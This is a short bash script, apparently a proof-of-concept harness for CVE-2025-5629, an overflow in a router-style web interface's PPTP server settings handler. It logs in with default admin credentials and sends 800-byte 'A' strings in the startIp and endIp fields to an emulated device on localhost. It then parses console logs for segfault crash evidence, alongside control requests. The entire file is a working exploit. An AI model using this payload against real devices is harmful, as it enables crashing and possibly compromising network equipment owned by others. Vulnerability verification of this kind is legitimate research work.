#!/bin/bash
# CVE-2025-5629 formal run v3: plain-text password login (verified), 6 controls + 6 overflow trials.
T=/home/lumu/tmp/ac10v1-probe; U=http://127.0.0.1:18107
RES=$T/poc5629_v3.txt; : > $RES
PW=$(echo -n 12345678)
login(){ rm -f $T/cj.txt; curl -s -m 12 -c $T/cj.txt -o /dev/null -d "username=admin&password=$PW" $U/login/Auth; grep -q password $T/cj.txt 2>/dev/null && echo OK || echo NOCOOKIE; }
trial(){ # label field payload
  local L=$(login); local BEFORE=$(stat -c %s $T/console.log)
  local args=(--data-urlencode "serverEn=1" --data-urlencode "mppe=0")
  if [ "$2" = startIp ]; then args+=(--data-urlencode "startIp=$3" --data-urlencode "endIp=192.168.0.200"); else args+=(--data-urlencode "startIp=192.168.0.100" --data-urlencode "endIp=$3"); fi
  local code=$(curl -s -m 12 -b $T/cj.txt -o $T/r.txt -w '%{http_code}' "${args[@]}" $U/goform/SetPptpServerCfg)
  sleep 3
  local NEW=$(tail -c +$((BEFORE+1)) $T/console.log)
  local fatal=$(echo "$NEW" | grep -a -c 'potentially unexpected fatal signal 11')
  local comm=$(echo "$NEW" | grep -a -o -E 'Comm: [a-z]+' | sort -u | tr -d '\n')
  local epc=$(echo "$NEW" | grep -a -o -E 'epc +: [0-9a-f]+' | head -1 | awk '{print $3}')
  local badva=$(echo "$NEW" | grep -a -o -E 'BadVA *: [0-9a-f]+' | head -1 | awk '{print $3}')
  echo "$1 login=$L http=$code fatal=$fatal $comm epc=$epc badva=$badva body=[$(head -c 40 $T/r.txt | tr -d '\r\n\t')]" | tee -a $RES
}
for i in 1 2 3; do trial "CONTROL_STARTIP_$i" startIp 192.168.0.100; done
for i in 1 2 3; do trial "CONTROL_ENDIP_$i" endIp 192.168.0.200; done
A800=$(printf 'A%.0s' $(seq 1 800))
for i in 1 2 3; do trial "POC_STARTIP800_$i" startIp "$A800"; done
for i in 1 2 3; do trial "POC_ENDIP800_$i" endIp "$A800"; done
echo "== DONE"
